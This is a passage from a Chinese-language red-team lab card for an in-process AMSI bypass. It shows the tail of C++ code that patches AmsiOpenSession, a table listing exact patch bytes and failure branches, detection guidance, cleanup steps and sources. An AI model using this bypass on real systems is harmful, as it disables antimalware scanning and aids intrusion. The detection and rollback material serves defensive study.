                         "disk amsi.dll read failed: " + winErr(derr));
    }
    DWORD diskRva = 0;
    if (!exportRvaFromDisk(disk, "AmsiOpenSession", diskRva) || diskRva != rva) {
        FreeLibrary(mod);
        throw PatchError(3, "E_VERIFY", "disk export RVA mismatch");
    }
    std::vector<BYTE> diskEntry = diskEntryBytes(disk, rva, kMaxPatchBytes);
    if (diskEntry.size() != kMaxPatchBytes) {
        FreeLibrary(mod);
        throw PatchError(3, "E_VERIFY", "disk entry bytes unavailable");
    }
    emitLog(1, "INFO", "disk.entry", 0, "disk export entry baseline loaded", kMaxPatchBytes);
    // 构造模式对应入口桩并带齐基线、备份路径
    PatchPlan plan; buildPatchBytes(cfg.mode, plan);
    plan.Rva = rva; plan.DiskBytes = disk; plan.BackupPath = cfg.backupPath;
    emitLog(1, "INFO", "patch.plan", 0,
            "patch plan: mode=" + cfg.modeName + " len=" + std::to_string(plan.PatchLen));
    // 守卫在改保护前构造，覆盖写入、刷新与探针全过程的异常回滚
    PatchState state; PatchGuard guard(state);
    applyPatch(entry, rva, plan, state);
    // 补丁后触发一次扫描验证返回码；探针返回码异常只记 WARN，不改补丁结果
    if (cfg.probe) {
        AmsiApi api;
        if (resolveAmsiApi(mod, entry, api)) runProbe(api, cfg.mode, cfg.scanString);
    }
    // 故意不调用 FreeLibrary：保留当前进程内已映射的补丁副本供靶场观测，进程退出自动释放
    guard.dismissed = true;
    emitLog(1, "INFO", "patch.active", 0,
            "patch active in current process only; use --restore or exit to clear");
    return 0;
}
}  // namespace
// main：程序入口；调用 run 并分层捕获 PatchError、std::exception 与未知异常，统一写 fatal 日志并返回 0–4。
// PatchError 原样透传 code 与「shortCode: detail」；标准异常与未知异常归 E_INTERNAL(2)，不输出未知异常内容。
int main(int argc, char** argv) {
    try { return run(argc, argv); }
    catch (const PatchError& e) {
        emitLog(3, "ERROR", "fatal", e.code, "aborted",
                (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {
        emitLog(3, "ERROR", "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        emitLog(3, "ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；正常路径仅保留当前进程映射直到进程退出，`--restore` 或进程退出是清理入口；`GetProcAddress` 缺失分支不改任何内存。
检测/噪声：成功路径产生 System32 `amsi.dll` 加载、`AmsiOpenSession` 入口字节改写与页保护翻转、一次 AMSI 初始化/会话/缓冲扫描调用；`fatal`/`skipped`/`patch.active` 为本程序自产日志，不含测试串原文、凭据或密钥。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不解析配置、不加载模块 | 0 | `E_OK` |
| `--selftest` | 完成四层配置合并并计算两方案补丁字节，`stdout` 输出 `selftest ok: ... no_memory_write=1`；不调用 `LoadLibraryW`/`VirtualProtect` | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `<PATCH_MODE>=fail` 正常补丁 | 写入 `B8 57 00 07 80 C3`、刷新指令缓存并按 `old` 还原保护；探针预期 `AmsiOpenSession` 返回 `0x80070057` 且 `session_null=1`，随后仍调用一次 `AmsiScanBuffer` | 0 | `E_OK`（`patch.applied`/`probe.open_session`/`probe.scan`/`patch.active`） |
| `<PATCH_MODE>=null-session` 正常补丁 | 写入 `48 B8 <imm64> FF E0`，跳入本 EXE 内 `NullSessionStub` 将 `*amsiSession` 置空并返回 `S_OK`；探针预期 `hr=S_OK` 且 `session_null=1` | 0 | `E_OK`（同上，`probe.unexpected` 仅在返回码不符时出现） |
| 探针返回码与预期模式不符 | 仅记 WARN（事件 `probe.unexpected`、`rc=3`），不回滚、不把补丁判失败；不同宿主对失败 HRESULT/空会话处理不同，需据实记录 | 0 | `E_OK`（`probe.unexpected`） |
| `LoadLibraryW("amsi.dll")` 失败或 `GetProcAddress("AmsiOpenSession")` 为 NULL（宿主未加载 `amsi.dll` 或仅用 `wscript`） | 记 WARN 并跳过补丁，不改动任何内存；`--restore` 下导出缺失按 `E_NOT_FOUND` 退出 1 | 0（补丁模式）／1（`--restore`） | `E_OK`（`module.reject`/`export.missing`/`skipped`）／`E_NOT_FOUND` |
| 加载的 `amsi.dll` 不在 System32、页非 `MEM_IMAGE`/不可执行、磁盘导出 RVA 不一致 | 在 `VirtualProtect` 前拒绝（非 System32 时释放模块），不改内存 | 3 | `E_VERIFY`（`module.reject`/`fatal`） |
| 内存入口字节与磁盘副本不一致且非本卡补丁形态（外部 hook） | 中止不覆写，避免破坏第三方代码；需按 `--restore` 备份或排查宿主 | 3 | `E_VERIFY`（`fatal`） |
| 入口已是本卡补丁字节 | 记 `patch.already_patched`，不覆盖备份文件，继续执行探针 | 0 | `E_OK`（`patch.already_patched`） |
| 原页保护非 `PAGE_EXECUTE_READ`（如已被 EDR 改为 RWX） | 记 `baseline.not_rx`，仍按 `VirtualProtect` 返回的 `old` 恢复，不硬编码 `0x20` | 0 或 4 | `E_OK`／`E_PERM`（视保护调用结果） |
| `VirtualProtect` 返回 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS` 或写入回读不符 | 由 `PatchGuard` 尝试写回原字节并恢复 `old`；回滚失败提示重启靶场进程 | 4 或 3 或 2 | `E_PERM`／`E_VERIFY`／`E_INTERNAL`（`patch.rollback`/`fatal`） |
| `--restore` 时备份缺失/RVA 不符/入口既非原字节也非已知补丁形态 | 拒绝覆写，保留当前入口字节 | 3 | `E_VERIFY`（`fatal`） |
| `<PATCH_MODE>`、`<LOG_LEVEL>`、`<SCAN_STRING>`、`--backup` 非法或显式 `--config` 不存在 | 参数校验阶段拒绝，不改内存 | 1（拒绝访问 4） | `E_ARG`／`E_PERM` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON` |
| JSON 字段类型非字符串 | 文件层拒绝 | 3 | `E_VERIFY` |

## 对应检测观测

以下观测点按库内 [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 第 1–5 节与 [机制与源码拆解](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 整理；本卡只做文档核对，未在实机采集事件，事件号与字段名以目标 Windows/PowerShell 版本 manifest 为准，规则名与阈值**写卡时回填**。

- **跨视角字节比对（主线索，方案 A/B 通用）**：按 PE 导出表定位进程内 `amsi.dll` 的 `AmsiOpenSession` RVA，把内存入口 6/12 字节与磁盘 `C:\Windows\System32\amsi.dll`、KnownDlls 副本对照。方案 A 命中固定序列 `B8 57 00 07 80 C3`（`mov eax, 0x80070057; ret`）；方案 B 形态为 `48 B8 <8 字节本进程代码地址> FF E0`，且跳转目标落在当前进程 EXE 的 `MEM_IMAGE` 代码页，无固定字节特征，只能靠差异比对与跳转目标归属识别。库内检测映射第 3.1 节已给出「`AmsiInitialize`/`AmsiOpenSession` 入口被改的未知字节只能靠对比」的方向；具体 YARA/内存扫描规则名与阈值**写卡时回填**，写法参考 [YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。
- **页保护翻转与指令缓存刷新**：`VirtualProtect` 将入口所在 `.text` 页从 `PAGE_EXECUTE_READ`（`0x20`）临时改为 `PAGE_EXECUTE_READWRITE`（`0x40`）再按 `old` 还原，`FlushInstructionCache` 随之调用。ETW-TI（`Microsoft-Windows-Threat-Intelligence`）的 `NtProtectVirtualMemory` 事件可带 `BaseAddress`、`RegionSize`、`OldProtect`/`NewProtect` 与调用栈（字段随 build 变化，消费需相应权限）；Sysmon 无通用页保护切换事件。原页保护非 RX 时可能出现 RWX 基线告警。对应规则名与阈值**写卡时回填**。
- **AMSI Operational / ETW 扫描事件异常或缺失**：PowerShell Analytic 通道 `Microsoft-Windows-PowerShell` 的 `PSTask.Amsi` 状态事件（如 `Amsi_Init`）在方案 A 下可出现 `AmsiOpenSession` 的失败 HRESULT（补丁桩为 `0x80070057`），方案 B 下返回 `S_OK` 但会话句柄为空，因此仅凭 HRESULT 无异常不能排除会话置空；结合该进程内 AMSI 扫描事件计数下降、会话关联缺失、以及 `AmsiScanBuffer` 返回码异常判断。Analytic 通道默认不落盘，需显式开启，且事件缓冲可能丢帧，不能把「没有事件」单独当作判定。对应规则名与阈值**写卡时回填**。
- **脚本块日志 4104 与内存扫描**：`Microsoft-Windows-PowerShell/Operational` 的 4104 由 PowerShell 引擎在脚本块编译阶段记录 `ScriptBlockText`/`ScriptBlockId`/`Path`，与本补丁无关，因此可出现「4104 记录了脚本块、同一时间窗 AMSI 会话/扫描事件缺失或失败」的对照形态。4104 文本中若出现 `AmsiOpenSession`、`GetProcAddress`、`VirtualProtect`、`0x80070057` 组合可作线索，但合法安全工具也会使用这些 API，需上下文判定；非 PowerShell 宿主（如直接调用 AMSI 的程序）没有 4104，需改以进程内 ETW 与内存扫描为主。规则方向见库内检测映射第 2.2、3.2 节与 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)。
- **Sysmon 与相关日志的盲区**：本进程自改 `amsi.dll` 入口**不产生** Sysmon 10（`ProcessAccess`，跨进程 `PROCESS_VM_WRITE`/`PROCESS_VM_OPERATION`）；Sysmon 7（`ImageLoad`）通常只记录 `amsi.dll` 从 System32 正常加载，方案 B 中自写桩位于当前 EXE 映像，不增加新的模块加载事件；Sysmon 25（`ProcessTampering`）对几字节函数入口改写未必命中，需实测确认。可见的周边事件是直接运行靶场 EXE 时的 Sysmon 1（`ProcessCreate`）与安全日志 4688，字段与配置见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 与 [Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)。这些日志属辅助关联，不能作为补丁本身的判据。
- **ATT&CK 回填**：`T1562.001`（Impair Defenses: Disable or Modify Tools，<https://attack.mitre.org/techniques/T1562.001/>），对应「禁用或修改安全工具/检测接口」的行为。库内本卡专属检测规则映射条目、规则名与阈值**写卡时回填**。

## 清理与回滚

- 程序内异常回滚：`PatchGuard` 在 `applyPatch` 成功改保护之后、探针完成之前覆盖整段流程；任何 `PatchError`、C++ 异常或未知异常都会调用 `rollbackPatch`，按 `state.Original` 写回入口字节、按 `state.OldProtect` 恢复页保护、刷新指令缓存并回读校验，记 `patch.rollback`。若回读不符或 `VirtualProtect` 被拒，终止已确认的自建靶场进程或恢复测试虚拟机快照，不手工改写系统 DLL。
- 主动还原：在靶场进程结束前运行 `AmsiOpenSession会话失效补丁.exe --restore --backup ./amsi_opensession_backup.txt`，程序核对备份 RVA 与入口形态后还原原字节并恢复 `old` 保护，记 `restore.applied`；入口已等于备份时记 `restore.not_needed`。补丁仅当前进程有效，进程退出即释放映射，不改动磁盘 `amsi.dll` 与 KnownDlls 副本，无需替换系统文件。
- 复验方法：还原后重新运行 `--selftest`（只读配置，不加载模块）并按备份中的 `RVA`/`BYTES` 用只读内存查看工具核对 `AmsiOpenSession` 入口与磁盘导出字节一致、`VirtualQuery` 的 `Protect` 与基线一致；再触发一次无害 `<SCAN_STRING>` 扫描，确认 `AmsiOpenSession` 返回 `S_OK` 且输出会话非空、`AmsiScanBuffer` 与 AMSI ETW 扫描事件恢复正常。
- 删除测试产物：删除编译产物 `AmsiOpenSession会话失效补丁.exe` 与 `.obj`、备份文件 `amsi_opensession_backup.txt`、重定向的 `stderr` 日志与临时 `cskf.json`；核对仓库中只保留本卡 Markdown，无二进制、日志或配置残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_PATCH_MODE`、`CSKF_SCAN_STRING`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_PATCH_MODE CSKF_SCAN_STRING CSKF_LOG_LEVEL`）；若为采集临时启用 PowerShell Analytic 通道、ETW 会话、Sysmon 配置或 4104 脚本块日志，用备份配置恢复并停掉自建会话、删除采集到的 `.etl`/`.evtx` 副本；复验 `Get-ChildItem Env:CSKF_*` 为空且事件采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元分段与收尾四节、写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-191 需求行与交付约定）。
- [AMSI 架构与绕过：检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md)（观测层次、PowerShell `Amsi_Init` 状态事件、4104、Sysmon 盲区、YARA/Sigma 规则方向）、[机制与源码拆解](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md)、[来源说明：AMSI 架构与绕过](../../../../参考资料/来源说明/红队与对抗/AMSI架构与绕过.md)。
- 上游原文：[AmsiOpenSession function](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiopensession.md)、[AmsiScanBuffer function](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiscanbuffer.md)、[AmsiInitialize function](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiinitialize.md)、[AmsiCloseSession function](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiclosesession.md)。
- 同类卡与日志说明：[AMSI AmsiScanBuffer 内存补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AmsiScanBuffer补丁.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。

### 官方文档与标准（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| AmsiOpenSession function (amsi.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiopensession> | 库内归档 commit `656e9656bfaef34dd29cd7ee9e1146aec17e924c`，文档 `ms.date 12/05/2018` | 文档 CC BY 4.0 |
| AmsiScanBuffer function (amsi.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiscanbuffer> | 同上归档，文档 `ms.date 02/05/2024`（以库内文件头为准） | 文档 CC BY 4.0 |
| AmsiInitialize / AmsiCloseSession function (amsi.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiinitialize> ；<https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiclosesession> | 库内归档同上 commit | 文档 CC BY 4.0 |
| VirtualProtect function (memoryapi.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> | 库内归档同上 commit，文档 `ms.date 02/05/2024` | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| MITRE ATT&CK：T1562.001 Impair Defenses: Disable or Modify Tools | The MITRE Corporation | <https://attack.mitre.org/techniques/T1562.001/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、HRESULT 常量、事件编号、ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；上游公开实现未并入本卡源码、不构成再授权。文中不包含真实 C2 地址、令牌、凭据、密钥与真实恶意代码，示例时间戳、地址、RVA 与测试串均为虚构或运行时确定值。
取得日期：2026-12-23。
